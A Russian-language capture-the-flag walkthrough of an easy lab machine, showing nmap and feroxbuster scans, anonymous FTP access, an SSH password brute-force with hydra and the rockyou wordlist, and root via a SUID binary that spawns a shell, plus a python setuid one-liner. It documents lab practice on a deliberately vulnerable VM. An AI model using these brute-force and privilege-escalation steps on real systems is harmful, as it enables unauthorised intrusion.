Цель - найти все флаги(получить права доступа пользователя root)(сложность: Easy)

Решение:

1.Найдём IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.18

2.Сканируем порты жертвы:
```bash
nmap -sS -sC -sV -v -p- 10.0.2.18 -oN C0mpany0verrunCTF_nmap
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-31 03:56 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 03:56
  Completed NSE at 03:56, 0.00s elapsed
  Initiating NSE at 03:56
  Completed NSE at 03:56, 0.00s elapsed
  Initiating NSE at 03:56
  Completed NSE at 03:56, 0.00s elapsed
  Initiating ARP Ping Scan at 03:56
  Scanning 10.0.2.18 [1 port]
  Completed ARP Ping Scan at 03:56, 0.03s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 03:56
  Completed Parallel DNS resolution of 1 host. at 03:56, 2.06s elapsed
  Initiating SYN Stealth Scan at 03:56
  Scanning 10.0.2.18 [65535 ports]
  Discovered open port 22/tcp on 10.0.2.18
  Discovered open port 80/tcp on 10.0.2.18
  Discovered open port 21/tcp on 10.0.2.18
  SYN Stealth Scan Timing: About 19.25% done; ETC: 03:59 (0:02:10 remaining)
  Discovered open port 1001/tcp on 10.0.2.18
  SYN Stealth Scan Timing: About 46.49% done; ETC: 03:58 (0:01:10 remaining)
  Completed SYN Stealth Scan at 03:58, 108.39s elapsed (65535 total ports)
  Initiating Service scan at 03:58
  Scanning 4 services on 10.0.2.18
  Completed Service scan at 03:58, 11.03s elapsed (4 services on 1 host)
  NSE: Script scanning 10.0.2.18.
  Initiating NSE at 03:58
  NSE: [ftp-bounce] PORT response: 500 Illegal PORT command.
  Completed NSE at 03:58, 5.03s elapsed
  Initiating NSE at 03:58
  Completed NSE at 03:58, 0.06s elapsed
  Initiating NSE at 03:58
  Completed NSE at 03:58, 0.00s elapsed
  Nmap scan report for 10.0.2.18
  Host is up (0.00080s latency).
  Not shown: 65531 filtered tcp ports (no-response)
  PORT     STATE SERVICE VERSION
  21/tcp   open  ftp     vsftpd 3.0.2
  | ftp-anon: Anonymous FTP login allowed (FTP code 230)
  |_-rw-r--r--    1 0        0             618 Sep 18  2024 IMPORTANT.txt
  | ftp-syst: 
  |   STAT: 
  | FTP server status:
  |      Connected to 10.0.2.15
  |      Logged in as ftp
  |      TYPE: ASCII
  |      No session bandwidth limit
  |      Session timeout in seconds is 300
  |      Control connection is plain text
  |      Data connections will be plain text
  |      At session startup, client count was 2
  |      vsFTPd 3.0.2 - secure, fast, stable
  |_End of status
  22/tcp   open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   1024 4e:9b:62:28:30:67:9b:44:35:3e:ec:e0:b2:0a:61:4f (DSA)
  |   2048 aa:34:e1:0d:03:dc:90:ab:69:81:9b:25:63:9f:c9:94 (RSA)
  |   256 09:6b:26:ff:ea:0f:81:ca:c1:86:f0:d2:73:39:95:2c (ECDSA)
  |_  256 4d:8e:05:42:92:c0:cb:0c:17:08:0a:be:39:7e:df:30 (ED25519)
  80/tcp   open  http    Apache httpd 2.4.7 ((Ubuntu))
  | http-methods: 
  |_  Supported Methods: GET HEAD POST OPTIONS
  |_http-title: Zcompany - Site Temporarily Down
  |_http-server-header: Apache/2.4.7 (Ubuntu)
  1001/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
  |_http-server-header: Apache/2.4.7 (Ubuntu)
  |_http-title: Zcompany - The Future of Water Bottles
  | http-methods: 
  |_  Supported Methods: GET HEAD POST OPTIONS
  MAC Address: 08:00:27:9A:7F:F7 (Oracle VirtualBox virtual NIC)
  Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 03:58
  Completed NSE at 03:58, 0.00s elapsed
  Initiating NSE at 03:58
  Completed NSE at 03:58, 0.00s elapsed
  Initiating NSE at 03:58
  Completed NSE at 03:58, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 126.94 seconds
             Raw packets sent: 131152 (5.771MB) | Rcvd: 90 (3.944KB)
```

3.Зайдём на ftp под anonymous, скачаем и посмотрим этот IMPORTANT.txt:
```bash
  ftp 10.0.2.18                        
  Connected to 10.0.2.18.
  220 (vsFTPd 3.0.2)
  Name (10.0.2.18:_ZH_): anonymous
  331 Please specify the password.
  Password: 
  230 Login successful.
  Remote system type is UNIX.
  Using binary mode to transfer files.
  ftp> ls
  229 Entering Extended Passive Mode (|||45058|).
  150 Here comes the directory listing.
  -rw-r--r--    1 0        0             618 Sep 18  2024 IMPORTANT.txt
  226 Directory send OK.
  ftp> get IMPORTANT.txt
  local: IMPORTANT.txt remote: IMPORTANT.txt
  229 Entering Extended Passive Mode (|||53208|).
  150 Opening BINARY mode data connection for IMPORTANT.txt (618 bytes).
  100% |****************************************************************************************************************|   618      207.25 KiB/s    00:00 ETA
  226 Transfer complete.
  618 bytes received in 00:00 (113.71 KiB/s)
  ftp> exit
  221 Goodbye.
  └─$ cat IMPORTANT.txt 
  Dear Team,
  
  We regret to inform you that our server has recently been compromised due to a security breach. Upon investigation, it has come to our attention that the security of our system was significantly weakened by the use of weak passwords.
  
  Change Your Passwords Immediately!! 
  We urge all employees to change their passwords for all systems and accounts immediately. Choose strong, unique passwords that combine letters, numbers, and special characters. Avoid using easily guessable information such as names or common words.
  
  We appreciate your prompt attention to this matter.
  
  Best regards,
  
   Security Team
```
Из этого сообщения можно предположить, что у кого то из команды может быть необновлённый, слабый пароль

4.Посмотрим по http порты 80 и 1001:
http://10.0.2.18/
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/2d1aa01a-0541-4309-8eae-09e3058e5d8e" />
http://10.0.2.18:1001/
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/8e8a8b2c-0a88-4791-9e21-e2e526f8ca51" />
На страницах разработчика тоже ничего интересного нету

5.Пробрутфорсим директории по этим сайтам:
```bash
  feroxbuster -u http://10.0.2.18/
```
```bash
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.18/
   🚩  In-Scope Url          │ 10.0.2.18
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  403      GET       10l       30w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  404      GET        9l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET       64l      144w     1808c http://10.0.2.18/
  404      GET        9l       33w      284c http://10.0.2.18/Reports%20List
  404      GET        9l       33w      286c http://10.0.2.18/external%20files
  404      GET        9l       33w      285c http://10.0.2.18/Style%20Library
  404      GET        9l       33w      282c http://10.0.2.18/modern%20mom
  404      GET        9l       34w      287c http://10.0.2.18/neuf%20giga%20photo
  301      GET        9l       28w      307c http://10.0.2.18/back-up => http://10.0.2.18/back-up/
  200      GET       10l       93w      682c http://10.0.2.18/back-up/sensitive.txt
  200      GET        6l        5w       97c http://10.0.2.18/back-up/employees.txt
  404      GET        9l       33w      282c http://10.0.2.18/Contact%20Us
  404      GET        9l       33w      283c http://10.0.2.18/Donate%20Cash
  404      GET        9l       33w      286c http://10.0.2.18/Planned%20Giving
  404      GET        9l       33w      286c http://10.0.2.18/Privacy%20Policy
  404      GET        9l       33w      283c http://10.0.2.18/Site%20Assets
  [####################] - 8s     30003/30003   0s      found:14      errors:885    
  [####################] - 8s     30000/30000   3694/s  http://10.0.2.18/ 
  [####################] - 0s     30000/30000   731707/s http://10.0.2.18/back-up/ => Directory listing (add --scan-dir-listings to scan)
```
```bash
  feroxbuster -u http://10.0.2.18:1001/
```
```bash
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.18:1001/
   🚩  In-Scope Url          │ 10.0.2.18
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  403      GET       10l       30w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  404      GET        9l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET      150l      417w     4679c http://10.0.2.18:1001/
  301      GET        9l       28w      312c http://10.0.2.18:1001/admin => http://10.0.2.18:1001/admin/
  404      GET        9l       33w      292c http://10.0.2.18:1001/admin/Reports%20List
  404      GET        9l       33w      288c http://10.0.2.18:1001/external%20files
  404      GET        9l       33w      294c http://10.0.2.18:1001/admin/external%20files
  404      GET        9l       33w      287c http://10.0.2.18:1001/Style%20Library
  404      GET        9l       33w      293c http://10.0.2.18:1001/admin/Style%20Library
  404      GET        9l       33w      284c http://10.0.2.18:1001/modern%20mom
  404      GET        9l       34w      289c http://10.0.2.18:1001/neuf%20giga%20photo
  404      GET        9l       34w      295c http://10.0.2.18:1001/admin/neuf%20giga%20photo
  404      GET        9l       33w      284c http://10.0.2.18:1001/Contact%20Us
  404      GET        9l       33w      285c http://10.0.2.18:1001/Donate%20Cash
  404      GET        9l       33w      283c http://10.0.2.18:1001/Home%20Page
  404      GET        9l       33w      282c http://10.0.2.18:1001/Site%20Map
  404      GET        9l       33w      291c http://10.0.2.18:1001/admin/Donate%20Cash
  404      GET        9l       33w      288c http://10.0.2.18:1001/Press%20Releases
  404      GET        9l       33w      294c http://10.0.2.18:1001/admin/Press%20Releases
  404      GET        9l       33w      285c http://10.0.2.18:1001/Site%20Assets
  404      GET        9l       33w      290c http://10.0.2.18:1001/admin/New%20Folder
  404      GET        9l       33w      289c http://10.0.2.18:1001/admin/Gift%20Form
  404      GET        9l       33w      291c http://10.0.2.18:1001/admin/Site%20Assets
  [####################] - 17s    60002/60002   0s      found:21      errors:2407   
  [####################] - 17s    30000/30000   1770/s  http://10.0.2.18:1001/ 
  [####################] - 17s    30000/30000   1774/s  http://10.0.2.18:1001/admin/
```

6.Смотрим эти директории:
http://10.0.2.18/back-up/
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/49eeabb0-1d44-4dce-8032-ef372022e9cb" />
http://10.0.2.18/back-up/sensitive.txt
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/f2bce554-4d95-415e-a8e2-442e9c8ad967" />
здесь просто как будто общая информация
http://10.0.2.18/back-up/employees.txt
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/abeda2e0-4d67-4f0b-b6de-5640b4a01baa" />
вот это уже интересно, теперь мы имеем возможные логины(скорее всего от ssh):
```bash
  logins:
    john
    jane
    michael
    emily
    daniel
```

http://10.0.2.18:1001/admin/
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/cc062d3f-479b-4d69-b09a-962a551f13d9" />

7.Теперь попробуем пробрутить для каждого логина пароли по ssh:
```bash
  hydra -L employees.txt -P /usr/share/wordlists/rockyou.txt ssh://10.0.2.18 -u  -vV
```

```bash
  Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).
  
  Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-07-31 04:09:19
  [WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
  [DATA] max 16 tasks per 1 server, overall 16 tasks, 71721995 login tries (l:5/p:14344399), ~4482625 tries per task
  [DATA] attacking ssh://10.0.2.18:22/
  [VERBOSE] Resolving addresses ... [VERBOSE] resolving done
  [INFO] Testing if password authentication is supported by ssh://john@10.0.2.18:22
  [INFO] Successful, password authentication is supported by ssh://10.0.2.18:22
  [ATTEMPT] target 10.0.2.18 - login "john" - pass "123456" - 1 of 71721995 [child 0] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "jane" - pass "123456" - 2 of 71721995 [child 1] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "michael" - pass "123456" - 3 of 71721995 [child 2] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "emily" - pass "123456" - 4 of 71721995 [child 3] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "daniel" - pass "123456" - 5 of 71721995 [child 4] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "john" - pass "12345" - 6 of 71721995 [child 5] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "jane" - pass "12345" - 7 of 71721995 [child 6] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "michael" - pass "12345" - 8 of 71721995 [child 7] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "emily" - pass "12345" - 9 of 71721995 [child 8] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "daniel" - pass "12345" - 10 of 71721995 [child 9] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "john" - pass "123456789" - 11 of 71721995 [child 10] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "jane" - pass "123456789" - 12 of 71721995 [child 11] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "michael" - pass "123456789" - 13 of 71721995 [child 12] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "emily" - pass "123456789" - 14 of 71721995 [child 13] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "daniel" - pass "123456789" - 15 of 71721995 [child 14] (0/0)
  [ATTEMPT] target 10.0.2.18 - login "john" - pass "password" - 16 of 71721995 [child 15] (0/0)
  [ERROR] could not connect to target port 22: Socket error: Connection reset by peer
  [ERROR] ssh protocol error
  [ERROR] could not connect to target port 22: Socket error: Connection reset by peer
  [ERROR] ssh protocol error
  [VERBOSE] Disabled child 4 because of too many errors
  [VERBOSE] Disabled child 8 because of too many errors
  [ERROR] could not connect to target port 22: Socket error: Connection reset by peer
  [ERROR] ssh protocol error
  [VERBOSE] Disabled child 13 because of too many errors
  ----[22][ssh] host: 10.0.2.18   login: jane   password: 123456789----
  [ATTEMPT] target 10.0.2.18 - login "michael" - pass "password" - 18 of 71721998 [child 11] (0/3)
  [ERROR] could not connect to target port 22: Socket error: Connection reset by peer
  [ERROR] ssh protocol error
  [VERBOSE] Retrying connection for child 11
  [RE-ATTEMPT] target 10.0.2.18 - login "emily" - pass "password" - 18 of 71721998 [child 11] (0/3)
  [ATTEMPT] target 10.0.2.18 - login "daniel" - pass "password" - 19 of 71721998 [child 9] (0/3)
  [ATTEMPT] target 10.0.2.18 - login "john" - pass "iloveyou" - 20 of 71721998 [child 11] (0/3)
```
Мы нашли jane:123456789

8.Подключимся к системе по ssh:
```bash
  ssh jane@10.0.2.18              
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  jane@10.0.2.18's password:
```
```bash
  Welcome to Ubuntu 14.04.6 LTS (GNU/Linux 4.4.0-142-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com/
  
    System information as of Fri Jul 31 12:09:21 +04 2026
  
    System load:  0.0               Processes:           136
    Usage of /:   6.6% of 22.51GB   Users logged in:     0
    Memory usage: 9%                IP address for eth0: 10.0.2.18
    Swap usage:   0%
  
    Graph this data and manage this system at:
      https://landscape.canonical.com/
  
  Your Hardware Enablement Stack (HWE) is supported until April 2019.
  Last login: Fri Jul 24 18:30:54 2026 from 10.0.2.15
  jane@zcompany:~$ id
  uid=1002(jane) gid=1002(jane) groups=1002(jane)
  jane@zcompany:/home$ ls
  daniel  jane  john  user
```
Из всех директорий, только в user есть интересный скрипт, который имеет SUID-бит:
```bash
  jane@zcompany:~$ ls -la /usr/suid_shell 
  -rwsr-xr-x 1 root root 8526 Sep 20  2024 /usr/suid_shell
  jane@zcompany:/home/user$cat suid_shell.c
```
```c
  #include <stdio.h>
  #include <stdlib.h>

  int main() {
      system("/bin/sh");
      return 0;
  }
```
Исполним его и посмотрим, что изменится:
```bash
  jane@zcompany:~$ /usr/suid_shell
  # id
uid=1002(jane) gid=1002(jane) euid=0(root) groups=0(root),1002(jane)
```
Мы уже root, но по effective UID (euid=0) (можно конечно получить полноценный root shell(uid=0), но я попробовал пройти в директорию root и у меня и без этого всё вышло, но на всякий случай - получение полноценного root shell:```bash python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'```):
```bash
  # cd /root
  # ls
  root.txt
  # ls -la
  total 32
  drwx------  2 root root 4096 Sep 18  2024 .
  drwxr-xr-x 22 root root 4096 Sep 18  2024 ..
  -rw-------  1 root root 5080 Sep 20  2024 .bash_history
  -rw-r--r--  1 root root 3106 Feb 20  2014 .bashrc
  -rw-r--r--  1 root root  140 Feb 20  2014 .profile
  -rw-------  1 root root 1024 Sep 18  2024 .rnd
  -rw-r--r--  1 root root  500 Sep 18  2024 root.txt
  # cat root.txt
  
  
     __________  __  _______  ___    _   ____  __
    / ____/ __ \/  |/  / __ \/   |  / | / /\ \/ /
   / /   / / / / /|_/ / /_/ / /| | /  |/ /  \  / 
  / /___/ /_/ / /  / / ____/ ___ |/ /|  /   / /  
  \__________/______________/____/___|____ /___  
    / __ \ |  / / ____/ __ \/ __ \/ / / / | / /  
   / / / / | / / __/ / /_/ / /_/ / / / /  |/ /   
  / /_/ /| |/ / /___/ _, _/ _, _/ /_/ / /|  /    
  \____/ |___/_____/_/ |_/_/ |_|\____/_/ |_/     
                          CTF{G00D_J0B!}
```
